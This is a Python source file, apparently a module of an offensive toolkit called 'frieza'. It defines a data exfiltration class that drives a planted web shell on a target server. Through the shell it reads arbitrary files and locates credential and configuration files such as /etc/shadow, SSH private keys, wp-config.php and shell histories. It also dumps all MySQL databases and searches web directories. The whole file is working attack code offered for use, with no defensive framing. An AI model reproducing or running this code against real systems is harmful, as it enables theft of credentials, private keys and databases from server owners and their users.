# ============================================================================
# FILE: frieza/modules/data_exfiltration.py - FULLY FLESHED OUT
# ============================================================================
import requests
import urllib3
import base64
from urllib.parse import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class DataExfiltration:
    """Advanced data exfiltration module."""
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = f"{url}/shell.php"
    
    def exfiltrate(self, file_path):
        """
        Exfiltrate data from a file.
        
        Args:
            file_path: Path to file to exfiltrate
        
        Returns:
            str: File contents
        """
        try:
            command = f"cat {file_path}"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=15, verify=False)
            return response.text
        except Exception as e:
            return f"Error: {str(e)}"
    
    def find_sensitive_files(self):
        """
        Search for sensitive files on the system.
        
        Returns:
            dict: Found sensitive files
        """
        sensitive_patterns = {
            'passwords': [
                '/etc/passwd',
                '/etc/shadow',
                '~/.ssh/id_rsa',
                '~/.ssh/authorized_keys'
            ],
            'configs': [
                '/etc/mysql/my.cnf',
                '/var/www/html/config.php',
                '/var/www/html/wp-config.php',
                '~/.bash_history',
                '~/.mysql_history'
            ],
            'backups': [
                '*.sql',
                '*.bak',
                '*.backup',
                '*.old'
            ]
        }
        
        results = {}
        
        for category, paths in sensitive_patterns.items():
            results[category] = []
            
            for path in paths:
                if '*' in path:
                    # Use find command for wildcards
                    command = f"find / -name '{path}' 2>/dev/null | head -10"
                else:
                    command = f"ls -la {path} 2>/dev/null"
                
                try:
                    response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
                    if response.text and len(response.text) > 0:
                        results[category].append({
                            'path': path,
                            'found': True,
                            'preview': response.text[:200]
                        })
                except:
                    continue
        
        return results
    
    def exfiltrate_database(self, db_name=None):
        """Dump entire database."""
        if db_name:
            command = f"mysqldump {db_name}"
        else:
            command = "mysqldump --all-databases"
        
        try:
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=60, verify=False)
            return response.text
        except Exception as e:
            return f"Error: {str(e)}"
    
    def search_for_strings(self, search_term, directory='/var/www/html'):
        """
        Search for specific strings in files.
        
        Args:
            search_term: String to search for
            directory: Directory to search in
        
        Returns:
            str: Search results
        """
        command = f"grep -r '{search_term}' {directory} 2>/dev/null"
        
        try:
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=30, verify=False)
            return response.text
        except Exception as e:
            return f"Error: {str(e)}"
